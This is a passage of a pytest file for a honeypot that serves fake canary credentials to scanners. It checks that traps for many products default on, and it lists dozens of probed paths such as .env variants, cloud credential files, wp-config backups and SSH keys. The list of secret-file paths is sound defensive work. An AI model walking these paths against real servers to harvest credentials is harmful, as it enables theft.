        "costs nothing upstream and only the leads it names spend one."
    )
    assert tbenv.SPA_BUILD_MANIFEST_ENABLED, (
        "HONEYPOT_SPA_BUILD_MANIFEST_ENABLED should default to True — the "
        "manifest itself spends no quota, and only a client that parsed it "
        "and fetched the chunk it names costs an issuance. Turning it off "
        "buys nothing and removes the one route here that distinguishes a "
        "response-parsing client from a dictionary replaying paths."
    )
    assert tbenv.FAKE_GIT_ENABLED, (
        "FAKE_GIT_ENABLED should default to True — the per-IP cache bounds "
        "quota burn and the dispatch still requires TRACEBIT_API_KEY."
    )
    assert tbenv.FAKE_SVN_ENABLED, (
        "FAKE_SVN_ENABLED should default to True — same per-IP cache and "
        "same TRACEBIT_API_KEY requirement as the git tree."
    )
    assert tbenv.VITE_FS_ENABLED
    assert tbenv.VITE_FS_SYSTEM_FILES_ENABLED
    assert tbenv.PHP_FILTER_LFI_ENABLED, (
        "HONEYPOT_PHP_FILTER_LFI_ENABLED should default to True — it "
        "resolves through the same file-read walk `/@fs/` already uses, "
        "so it furnishes no new file and spends no canary the webroot "
        "probe for the same file would not have spent. Off, the read "
        "returns a body that cannot have come from the filter the client "
        "named, which is a tell as well as a lost credential."
    )
    assert tbenv.WEBSHELL_ENABLED
    assert tbenv.WEBSHELL_SWEEP_ENABLED, (
        "HONEYPOT_WEBSHELL_SWEEP_ENABLED should default to True — the literal "
        "shell-name list cannot track a per-cohort dictionary, and the "
        "distinct-name gate keeps a one-off prober on the same 404 the router "
        "already returns."
    )
    assert tbenv.FILE_UPLOAD_ENABLED
    assert tbenv.LLM_ENDPOINT_ENABLED
    assert tbenv.LITELLM_ADMIN_ENABLED, (
        "HONEYPOT_LITELLM_ADMIN_ENABLED should default to True — dispatch "
        "already requires an issuing key on top of this switch, so a "
        "keyless deployment 404s the family without needing it off."
    )
    assert tbenv.WP_REST_INDEX_ENABLED, (
        "HONEYPOT_WP_REST_INDEX_ENABLED should default to True — the REST "
        "index is the discovery document the WordPress traps behind it are "
        "reached through, so an install with it off hides them."
    )
    assert tbenv.MCP_SERVER_ENABLED
    assert tbenv.AGENT_CARD_ENABLED, (
        "HONEYPOT_AGENT_CARD_ENABLED should default to True — the cards "
        "carry no credential and spend no upstream quota, and only a "
        "client that parsed one and called the endpoint it names costs an "
        "issuance. Off, the discovery sweep that reaches these paths ends "
        "on a 404 and leaves nothing behind but the path list."
    )
    assert tbenv.SONICWALL_ENABLED
    assert tbenv.CISCO_WEBVPN_ENABLED
    assert tbenv.IVANTI_VPN_ENABLED
    assert tbenv.ASPERA_FASPEX_ENABLED
    assert tbenv.FORTIGATE_VPN_ENABLED
    assert tbenv.HIKVISION_ENABLED
    assert tbenv.HNAP1_ENABLED
    assert tbenv.SOHO_ROUTER_ENABLED
    assert tbenv.CGI_TRAVERSAL_RCE_ENABLED
    assert tbenv.SERVER_STATUS_ENABLED
    assert tbenv.GEOSERVER_ENABLED
    assert tbenv.LIFERAY_ENABLED
    assert tbenv.COLDFUSION_ENABLED
    assert tbenv.CONFLUENCE_ENABLED
    assert tbenv.SAP_METADATAUPLOADER_ENABLED
    assert tbenv.GRAVITY_SMTP_ENABLED
    assert tbenv.CITRIX_GATEWAY_ENABLED
    assert tbenv.RDWEB_ENABLED
    assert tbenv.EXCHANGE_ENABLED
    assert tbenv.GLOBALPROTECT_ENABLED
    assert tbenv.SOPHOS_VPN_ENABLED
    assert tbenv.BARRACUDA_VPN_ENABLED
    assert tbenv.CHECKPOINT_ENABLED, (
        "HONEYPOT_CHECKPOINT_ENABLED should default to True — the "
        "multi-vendor edge sweep gets a portal from every other vendor "
        "trap here, and being the one vendor that 404s is a property of "
        "this software rather than of the deployment."
    )
    assert tbenv.F5_BIGIP_ENABLED
    assert tbenv.DOCKER_REGISTRY_ENABLED
    assert tbenv.DOCKER_DAEMON_ENABLED
    assert tbenv.NEXTJS_ENABLED
    assert tbenv.CMD_INJECTION_ENABLED
    assert tbenv.PHP_CGI_LIVENESS_ENABLED
    assert tbenv.WEBAPP_FORM_ENABLED
    assert tbenv.OPENAPI_SWAGGER_ENABLED
    assert tbenv.DRUPAL_ENABLED
    assert tbenv.JOOMLA4_CONFIG_ENABLED
    assert tbenv.TOMCAT_PATH_BYPASS_ENABLED
    assert tbenv.SPRING_GATEWAY_ENABLED
    assert tbenv.BACKUP_ARCHIVE_ENABLED
    assert tbenv.NEXTAUTH_ENABLED, (
        "HONEYPOT_NEXTAUTH_ENABLED should default to True — no branch on "
        "the auth surface issues a canary, so it costs nothing upstream."
    )
    assert tbenv.WP_LOGIN_ENABLED
    assert tbenv.WP_USER_ENUM_ENABLED
    assert tbenv.WP_BATCH_API_ENABLED
    assert tbenv.WP_REST_ROUTE_ALIAS_ENABLED, (
        "HONEYPOT_WP_REST_ROUTE_ALIAS_ENABLED should default to True — "
        "WordPress serves every REST route at both `/wp-json/<route>` and "
        "`?rest_route=/<route>`, so with the alias off every WP-REST trap "
        "is reachable by one address and bypassable by the other."
    )
    assert tbenv.GRAPHQL_ENABLED
    assert tbenv.TELESCOPE_ENABLED
    assert tbenv.RAY_JOBS_ENABLED, (
        "HONEYPOT_RAY_JOBS_ENABLED should default to True — the cluster "
        "launcher config in the scheduler lane names this host's own "
        "dashboard, so a deployment serving that config with the dashboard "
        "off advertises an endpoint it 404s, the same "
        "config-names-a-dead-endpoint drift the namespace guards exist to "
        "stop. It mints no canary, so there is no quota to protect."
    )
    assert tbenv.OIDC_DISCOVERY_ENABLED
    assert tbenv.OIDC_ENDPOINTS_ENABLED, (
        "HONEYPOT_OIDC_ENDPOINTS_ENABLED should default to True — the "
        "discovery document advertises these addresses, so leaving them "
        "off means publishing a document whose every link 404s."
    )
    assert tbenv.PHPMYADMIN_ENABLED
    assert tbenv.ADMINER_ENABLED
    assert tbenv.WHM_ENABLED
    assert tbenv.VITE_FS_ENABLED
    assert tbenv.DS_STORE_ENABLED
    assert tbenv.WEBLOGIC_CONSOLE_ENABLED
    assert tbenv.WP_SETUP_CONFIG_ENABLED
    assert tbenv.THREECX_ENABLED


def test_tarpit_enabled_by_default():
    assert tbenv.TARPIT_ENABLED


def test_no_path_is_claimed_by_two_traps():
    """`_TRAP_BY_PATH` is built by iterating `CANARY_TRAPS` in order, so a
    path listed under two traps silently resolves to whichever trap is
    declared later — the earlier trap's renderer becomes unreachable for
    that path with no error anywhere. Adding a plausible-looking filename
    to a growing path table is exactly how that happens, so assert the
    registry has no overlap at all rather than trusting review to catch it.
    """
    owners: dict[str, list[str]] = {}
    for trap in tbenv.CANARY_TRAPS:
        for path in trap.paths:
            owners.setdefault(path.lower(), []).append(trap.name)
    collisions = {p: names for p, names in owners.items() if len(names) > 1}
    assert not collisions, (
        f"paths claimed by more than one CanaryTrap: {collisions}. "
        f"The last-declared trap wins; drop the duplicate or move the path."
    )


@pytest.mark.parametrize("path", [
    # Regression: dispatch order in `handle()` runs the tarpit check
    # before the canary-trap lookup, so any path that matches both was
    # silently shadowed by tarpit and never reached the canary
    # renderer. `is_tarpit_path` now exempts paths with a CanaryTrap
    # entry so the canary fires as documented.
    "/.env.production",
    "/.env.prod",
    "/.env.live",
    "/.env.local",
    "/.env.dev",
    "/.env.development.local",
    "/.env.test.local",
    "/.env.staging",
    "/.env.example",
    "/.env.ci",
    "/.env.save",
    "/.env.private",
    "/.env.docker",
    "/.env.override",
    "/.env2",
    "/.env_bak",
    "/.env_old",
    "/.env_orig",
    "/.env_priv",
    "/.env_example",
    "/.environ",
    "/.env.vault",
    "/.env.vault.bak",
    "/.env.vault.example",
    "/mailer/.env",
    "/opt/.env",
    "/srv/.env",
    "/var/www/.env",
    "/app/.env",
    "/sendgrid/.env",
    "/postmark/.env",
    "/mailjet/.env",
    "/brevo/.env",
    "/mailgun/.env",
    "/mailing/.env",
    "/mail/.env",
    "/mailserver/.env",
])
def test_canary_trap_paths_do_not_match_tarpit(path):
    assert path.lower() in tbenv._TRAP_BY_PATH, (
        f"{path!r} should be a CanaryTrap entry"
    )
    assert not tbenv.is_tarpit_path(path), (
        f"{path!r} matches is_tarpit_path — tarpit dispatch (line 6806) "
        f"runs before canary dispatch and would shadow the canary trap"
    )


# --- Canary-backed file traps ---

FAKE_TRACEBIT = {
    "aws": {
        "awsAccessKeyId": "AKIAFAKEEXAMPLE01",
        "awsSecretAccessKey": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
        "awsSessionToken": "FwoGZXIvYXdzEXAMPLEFAKE=",
        "awsExpiration": "2030-01-01T00:00:00Z",
        "awsConfirmationId": "conf-aws-1",
    },
    "ssh": {
        "sshIp": "203.0.113.99",
        "sshPrivateKey": "-----BEGIN OPENSSH PRIVATE KEY-----\nFAKEKEY\n-----END OPENSSH PRIVATE KEY-----",
        "sshPublicKey": "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFAKE canary@flux",
        "sshExpiration": "2030-01-01T00:00:00Z",
        "sshConfirmationId": "conf-ssh-1",
    },
    "http": {
        "gitlab-username-password": {
            "credentials": {"username": "deploybot42", "password": "p@ssCanaryValue"},
            "hostNames": ["gitlab.canary.example"],
            "expiresAt": "2030-01-01T00:00:00Z",
            "browserDeploymentId": "bd-gup-1",
            "confirmationId": "conf-gup-1",
        },
        "gitlab-cookie": {
            "credentials": {"name": "_gitlab_session", "value": "cookieCanaryValue"},
            "hostNames": ["gitlab.canary.example"],
            "expiresAt": "2030-01-01T00:00:00Z",
            "browserDeploymentId": "bd-gc-1",
            "confirmationId": "conf-gc-1",
        },
    },
}


@pytest.mark.parametrize("path,needle", [
    ("/.aws/credentials", b"aws_access_key_id = AKIAFAKEEXAMPLE01"),
    # Home-dir + webroot-prefix variants — same INI render shape; the
    # scanner-dict matrix walks these alongside `.boto`, `.bash_history`.
    ("/root/.aws/credentials", b"aws_access_key_id = AKIAFAKEEXAMPLE01"),
    ("/home/ubuntu/.aws/credentials", b"aws_access_key_id = AKIAFAKEEXAMPLE01"),
    ("/home/ec2-user/.aws/credentials", b"aws_access_key_id = AKIAFAKEEXAMPLE01"),
    ("/home/app/.aws/credentials", b"aws_access_key_id = AKIAFAKEEXAMPLE01"),
    # Bare `/credentials` — webroot-dropped AWS INI shape.
    ("/credentials", b"aws_access_key_id = AKIAFAKEEXAMPLE01"),
    ("/.aws/config", b"aws_access_key_id = AKIAFAKEEXAMPLE01"),
    # `.boto` is the AWS Python SDK / `gsutil` legacy config; same canary in
    # the `[Credentials]` section as `.aws/credentials`. Includes a per-profile
    # `[profile prod]` section that also carries the canary, so a per-section
    # grep still picks it up.
    ("/.boto", b"aws_access_key_id = AKIAFAKEEXAMPLE01"),
    ("/.boto", b"[profile prod]"),
    ("/.boto3", b"aws_access_key_id = AKIAFAKEEXAMPLE01"),
    ("/root/.boto", b"aws_access_key_id = AKIAFAKEEXAMPLE01"),
    ("/home/.boto", b"aws_access_key_id = AKIAFAKEEXAMPLE01"),
    # `.amplifyrc` carries `accessKeyId` / `secretAccessKey` in JSON. Field-keyed
    # harvesters look for the camelCase keys, so place the canary there.
    ("/.amplifyrc", b'"accessKeyId": "AKIAFAKEEXAMPLE01"'),
    ("/.amplifyrc", b'"secretAccessKey":'),
    ("/.pgpass", b":deploybot42:p@ssCanaryValue"),
    # `.htpasswd` lines are `username:hash` — the canary value is the
    # username (`deploybot42`); the hash is per-hit bcrypt-shaped (not a
    # real bcrypt — see `_fake_bcrypt_hash`) so the file isn't a
    # fleet-wide fingerprint.
    ("/.htpasswd", b"deploybot42:$2y$10$"),
    ("/.htpasswd", b"admin:$2y$10$"),
    ("/.htpasswd", b"backup:$2y$10$"),
    ("/.claude/.credentials.json", b'"accessToken": "AKIAFAKEEXAMPLE01"'),
    ("/wp-config.php", b"define('AWS_ACCESS_KEY_ID', 'AKIAFAKEEXAMPLE01');"),
    ("/wp-config.php.old", b"define('AWS_ACCESS_KEY_ID', 'AKIAFAKEEXAMPLE01');"),
    ("/wp-config.php.save", b"define('AWS_ACCESS_KEY_ID', 'AKIAFAKEEXAMPLE01');"),
    ("/wp-config.php.txt", b"define('AWS_ACCESS_KEY_ID', 'AKIAFAKEEXAMPLE01');"),
    ("/wp-config.php.swp", b"define('AWS_ACCESS_KEY_ID', 'AKIAFAKEEXAMPLE01');"),
    ("/wp-config.php~", b"define('AWS_ACCESS_KEY_ID', 'AKIAFAKEEXAMPLE01');"),
    # Leading-dot vim swap file — the naming convention real vim uses.
    ("/.wp-config.php.swp", b"define('AWS_ACCESS_KEY_ID', 'AKIAFAKEEXAMPLE01');"),
    # WP-shipped sample template + distribution-template siblings.
    ("/wp-config-sample.php", b"define('AWS_ACCESS_KEY_ID', 'AKIAFAKEEXAMPLE01');"),
    ("/wp-config.php.dist", b"define('AWS_ACCESS_KEY_ID', 'AKIAFAKEEXAMPLE01');"),
    ("/wp-config-backup.php", b"define('AWS_ACCESS_KEY_ID', 'AKIAFAKEEXAMPLE01');"),
    # Magento 2 env.php — AWS canary lands in the `system.default.aws_s3`
    # slot alongside the S3 bucket name. Grep-based scanners keying on
    # `access_key` / `secret_key` also match the field names here.
    ("/app/etc/env.php", b"'access_key' => 'AKIAFAKEEXAMPLE01'"),
    ("/app/etc/env.php", b"'secret_key' => 'wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY'"),
    ("/app/etc/env.php.bak", b"'access_key' => 'AKIAFAKEEXAMPLE01'"),
    ("/magento/app/etc/env.php", b"'access_key' => 'AKIAFAKEEXAMPLE01'"),
    ("/magento2/app/etc/env.php", b"'access_key' => 'AKIAFAKEEXAMPLE01'"),
    ("/shop/app/etc/env.php", b"'access_key' => 'AKIAFAKEEXAMPLE01'"),
    ("/store/app/etc/env.php", b"'access_key' => 'AKIAFAKEEXAMPLE01'"),
    ("/var/www/html/app/etc/env.php", b"'access_key' => 'AKIAFAKEEXAMPLE01'"),
    # Sibling Magento 1.x local.xml alias — same render, so the canary
    # still lands in the AWS-S3 slot regardless of which filename the
    # scanner dict walks.
    ("/app/etc/local.xml", b"'access_key' => 'AKIAFAKEEXAMPLE01'"),
    ("/app/etc/config.php", b"'access_key' => 'AKIAFAKEEXAMPLE01'"),
    ("/%61%70%70/%65%74%63/%65%6e%76.%70%68%70", b"'access_key' => 'AKIAFAKEEXAMPLE01'"),
    ("/backup/wp-config.php", b"define('AWS_ACCESS_KEY_ID', 'AKIAFAKEEXAMPLE01');"),
    # Absolute-webroot path-traversal variants — scanner dicts walk
    # canonical Apache / nginx install paths.
    ("/var/www/wp-config.php", b"define('AWS_ACCESS_KEY_ID', 'AKIAFAKEEXAMPLE01');"),
    ("/var/www/html/wp-config.php", b"define('AWS_ACCESS_KEY_ID', 'AKIAFAKEEXAMPLE01');"),
    ("/srv/www/wp-config.php", b"define('AWS_ACCESS_KEY_ID', 'AKIAFAKEEXAMPLE01');"),
    ("/%77%70%2d%63%6f%6e%66%69%67.%70%68%70.%62%61%6b", b"define('AWS_ACCESS_KEY_ID', 'AKIAFAKEEXAMPLE01');"),
    ("/backup.sql", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/config.json", b'"access_key_id": "AKIAFAKEEXAMPLE01"'),
    ("/firebase.json", b'"private_key_id": "AKIAFAKEEXAMPLE01"'),
    ("/firebase-config.json", b'"private_key_id": "AKIAFAKEEXAMPLE01"'),
    ("/firebase-adminsdk.json", b'"private_key_id": "AKIAFAKEEXAMPLE01"'),
    ("/gcp-service-account.json", b'"private_key_id": "AKIAFAKEEXAMPLE01"'),
    ("/.config/gcloud/application_default_credentials.json", b'"private_key_id": "AKIAFAKEEXAMPLE01"'),
    ("/.docker/config.json", b'"auths"'),
    ("/docker-compose.yml", b"AWS_ACCESS_KEY_ID: AKIAFAKEEXAMPLE01"),
    ("/docker-compose.prod.yml", b"AWS_ACCESS_KEY_ID: AKIAFAKEEXAMPLE01"),
    ("/docker-compose.production.yaml", b"AWS_ACCESS_KEY_ID: AKIAFAKEEXAMPLE01"),
    ("/docker-compose.staging.yml", b"AWS_ACCESS_KEY_ID: AKIAFAKEEXAMPLE01"),
    ("/docker-compose.override.yml", b"AWS_ACCESS_KEY_ID: AKIAFAKEEXAMPLE01"),
    ("/.github/workflows/ci.yml", b"AWS_ACCESS_KEY_ID: AKIAFAKEEXAMPLE01"),
    ("/.gitlab-ci.yml", b"AWS_ACCESS_KEY_ID: AKIAFAKEEXAMPLE01"),
    ("/jenkinsfile", b"AWS_ACCESS_KEY_ID = 'AKIAFAKEEXAMPLE01'"),
    ("/bitbucket-pipelines.yml", b"export AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/appveyor.yml", b"AWS_ACCESS_KEY_ID: AKIAFAKEEXAMPLE01"),
    ("/actuator/env", b'"AWS_ACCESS_KEY_ID"'),
    ("/actuator/env", b'"value": "AKIAFAKEEXAMPLE01"'),
    ("/env", b'"activeProfiles"'),
    ("/manage/env", b'"activeProfiles"'),
    ("/management/env", b"applicationConfig"),
    ("/api/actuator/env", b"applicationConfig"),
    # Spring Boot Actuator surface beyond /env — every endpoint emits
    # the canary AWS access key id in a place a credential harvester
    # would grep raw bytes for.
    ("/actuator/heapdump", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/actuator/heapdump", b"JAVA PROFILE 1.0.2"),
    ("/api/actuator/heapdump", b"AWS_SECRET_ACCESS_KEY="),
    ("/manage/heapdump", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/actuator/configprops", b'"accessKey": "AKIAFAKEEXAMPLE01"'),
    ("/actuator/configprops", b'"prefix": "spring.datasource"'),
    ("/management/configprops", b'"accessKey": "AKIAFAKEEXAMPLE01"'),
    ("/actuator/health", b'"status": "UP"'),
    ("/actuator/health", b'"accessKeyId": "AKIAFAKEEXAMPLE01"'),
    ("/api/actuator/health", b"jdbc:postgresql://prod_rw:"),
    ("/actuator/mappings", b"AKIAFAKEEXAMPLE01"),
    ("/actuator/mappings", b"dispatcherServlets"),
    ("/actuator/threaddump", b"AKIAFAKEEXAMPLE01"),
    ("/actuator/threaddump", b'"threadState"'),
    # actuator-heapdump 1.x alias `/dump` — same render as `/heapdump`.
    ("/actuator/dump", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/manage/dump", b"JAVA PROFILE 1.0.2"),
    # actuator-health alias `/healthcheck` — same render as `/health`.
    ("/actuator/healthcheck", b'"status": "UP"'),
    ("/api/actuator/healthcheck", b"jdbc:postgresql://prod_rw:"),
    # actuator-jolokia (Jolokia v1 list response). Canary lands in
    # Runtime MBean's InputArguments / SystemProperties description.
    ("/actuator/jolokia", b"AKIAFAKEEXAMPLE01"),
    ("/actuator/jolokia/list", b"DiagnosticCommand"),
    ("/jolokia", b"AKIAFAKEEXAMPLE01"),
    ("/jolokia/list", b"vmCommandLine"),
    ("/management/jolokia", b"AKIAFAKEEXAMPLE01"),
    # actuator-flyway — canary in init/seed migration description text.
    ("/actuator/flyway", b"AKIAFAKEEXAMPLE01"),
    ("/actuator/flyway", b"V1__init.sql"),
    ("/api/actuator/flyway", b"AKIAFAKEEXAMPLE01"),
    # actuator-scheduledtasks — canary in WebhookPoller task target.
    ("/actuator/scheduledtasks", b"AKIAFAKEEXAMPLE01"),
    ("/actuator/scheduledtasks", b"WebhookPoller"),
    ("/manage/scheduledtasks", b"AKIAFAKEEXAMPLE01"),
    # actuator-refresh — canary in last-rotation property entry.
    ("/actuator/refresh", b"AKIAFAKEEXAMPLE01"),
    ("/actuator/refresh", b"spring.datasource.password"),
    ("/management/refresh", b"AKIAFAKEEXAMPLE01"),
    ("/application.properties", b"aws.access.key.id=AKIAFAKEEXAMPLE01"),
    ("/application.yml", b"access-key-id: AKIAFAKEEXAMPLE01"),
    ("/.env.production", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env.prod", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env.live", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env.local", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env.dev", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env.development", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env.development.local", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env.test", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env.test.local", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env.staging", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env.example", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env.example.local", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env.ci", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env.save", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env.private", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env.docker", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env.override", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env2", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env_bak", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env_old", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env_orig", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env_priv", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env_example", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.environ", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/mailer/.env", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/opt/.env", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/srv/.env", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/var/www/.env", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/app/.env", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env.vault", b"DOTENV_VAULT_PRODUCTION="),
    ("/.env.vault", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env.vault.bak", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/.env.vault.example", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    # Vite `/@vite/env` dev-mode env-leak — flat-key `context.define`
    # exposes `VITE_*` env vars. Scanners grep raw bytes for AWS/AKIA,
    # so the canary access key sits in both `VITE_AWS_*` slots and
    # the bare `VITE_API_KEY` slot (different scanner dictionaries key
    # on each).
    ("/@vite/env", b"context.define"),
    ("/@vite/env", b'"import.meta.env.VITE_API_KEY":"AKIAFAKEEXAMPLE01"'),
    ("/@vite/env", b'"import.meta.env.VITE_AWS_ACCESS_KEY_ID":"AKIAFAKEEXAMPLE01"'),
    # `vercel.json` — Vercel project-config file. Scanner harvesters
    # grep `env`, `build.env`, and `headers[]` slots for AWS/AKIA, so
    # the canary access key + secret sit in all three. Webroot-prefix
    # variants share one renderer.
    ("/vercel.json", b'"AWS_ACCESS_KEY_ID": "AKIAFAKEEXAMPLE01"'),
    ("/vercel.json", b'"x-aws-access-key-id"'),
    ("/vercel.json", b'"framework": "nextjs"'),
    ("/app/vercel.json", b'"AWS_ACCESS_KEY_ID": "AKIAFAKEEXAMPLE01"'),
    ("/var/task/vercel.json", b'"AWS_ACCESS_KEY_ID": "AKIAFAKEEXAMPLE01"'),
    ("/usr/src/app/vercel.json", b'"AWS_ACCESS_KEY_ID": "AKIAFAKEEXAMPLE01"'),
    ("/srv/app/vercel.json", b'"AWS_ACCESS_KEY_ID": "AKIAFAKEEXAMPLE01"'),
    ("/home/node/app/vercel.json", b'"AWS_ACCESS_KEY_ID": "AKIAFAKEEXAMPLE01"'),
    ("/opt/app/vercel.json", b'"AWS_ACCESS_KEY_ID": "AKIAFAKEEXAMPLE01"'),
    ("/workspace/vercel.json", b'"AWS_ACCESS_KEY_ID": "AKIAFAKEEXAMPLE01"'),
    ("/debug/pprof/", b"heap profile:"),
    ("/debug/pprof/heap", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/debug/pprof/cmdline", b"AWS_SECRET_ACCESS_KEY="),
    ("/debug/pprof/goroutine", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/debug/pprof/allocs", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/api/debug/pprof/heap", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/phpinfo.php", b"AKIAFAKEEXAMPLE01"),
    # phpinfo alias additions — same render shape, AWS canary present.
    ("/php_info.php", b"AKIAFAKEEXAMPLE01"),
    ("/phpinfo", b"AKIAFAKEEXAMPLE01"),
    ("/pinfo.php", b"AKIAFAKEEXAMPLE01"),
    ("/i.php", b"AKIAFAKEEXAMPLE01"),
    ("/pi.php", b"AKIAFAKEEXAMPLE01"),
    # /env.* (no leading dot) — env-production render returns the
    # same `AWS_ACCESS_KEY_ID=` shape.
    ("/env.bak", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    ("/env.txt", b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01"),
    # gcp-credentials-json alias additions — same `type: service_account` shape.
    ("/.gcp/credentials.json", b'"type": "service_account"'),
    ("/google-credentials.json", b'"type": "service_account"'),
    ("/service_account.json", b'"type": "service_account"'),
    ("/gcp-key.json", b'"type": "service_account"'),
    # aws-credentials-file backup-rotation variants.
    ("/.aws/credentials.bak", b"aws_access_key_id"),
    ("/.aws/credentials.old", b"aws_access_key_id"),
    # aws-credentials-csv — AWS Console IAM-user-creation download.
    # Five-column shape with the Console password alongside the access
    # key. Field-keyed harvesters greppe row 2 cols 3+4 for AKIA bytes.
    ("/credentials.csv", b"User name,Password,Access key ID,Secret access key,Console login link"),
    ("/credentials.csv", b",AKIAFAKEEXAMPLE01,wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY,"),
    ("/credentials.csv", b"signin.aws.amazon.com/console"),
    ("/aws-credentials.csv", b"AKIAFAKEEXAMPLE01"),
    ("/new_user_credentials.csv", b"AKIAFAKEEXAMPLE01"),
    ("/admin/credentials.csv", b"AKIAFAKEEXAMPLE01"),
    ("/backend/credentials.csv", b"AKIAFAKEEXAMPLE01"),
    ("/iam/credentials.csv", b"AKIAFAKEEXAMPLE01"),
    # aws-access-keys-csv — AWS Console "Create access key" two-column
    # download for an existing IAM user. Also catches `rootkey.csv`
    # (deprecated root-account access-key download, retired 2014 but
    # still walked by scanner dictionaries).
    ("/accesskeys.csv", b"Access key ID,Secret access key"),
    ("/accesskeys.csv", b"AKIAFAKEEXAMPLE01,wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"),
    ("/access_keys.csv", b"AKIAFAKEEXAMPLE01"),
    ("/rootkey.csv", b"AKIAFAKEEXAMPLE01"),
    ("/root-key.csv", b"AKIAFAKEEXAMPLE01"),
    # terraform-tfstate webroot-prefix variants.
    ("/terraform/terraform.tfstate", b"AKIAFAKEEXAMPLE01"),
    ("/infra/terraform.tfstate", b"AKIAFAKEEXAMPLE01"),
    ("/infrastructure/terraform.tfstate", b"AKIAFAKEEXAMPLE01"),
    ("/ops/terraform.tfstate", b"AKIAFAKEEXAMPLE01"),
    ("/id_rsa", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/.ssh/id_rsa", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/.ssh/id_ed25519", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/.ssh/id_dsa", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/root/.ssh/id_rsa", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/home/.ssh/id_rsa", b"BEGIN OPENSSH PRIVATE KEY"),
    # User-named home-dir variants — mirror the bash-history /
    # aws-credentials-file expansion matrix.
    ("/home/ubuntu/.ssh/id_rsa", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/home/ec2-user/.ssh/id_rsa", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/home/node/.ssh/id_rsa", b"BEGIN OPENSSH PRIVATE KEY"),
    # SSH1 / FIDO2 / editor-backup variants — same render shape.
    ("/.ssh/identity", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/.ssh/identity_key", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/.ssh/identity.key", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/.ssh/id_rsa.priv", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/.ssh/id_rsa_key", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/.ssh/id_dsa.priv", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/.ssh/id_dsa_key", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/.ssh/id_dsa.key~", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/.ssh/id_ed25519_key", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/.ssh/id_ed25519_sk", b"BEGIN OPENSSH PRIVATE KEY"),
    ("/.ssh/id_ecdsa_key", b"BEGIN OPENSSH PRIVATE KEY"),
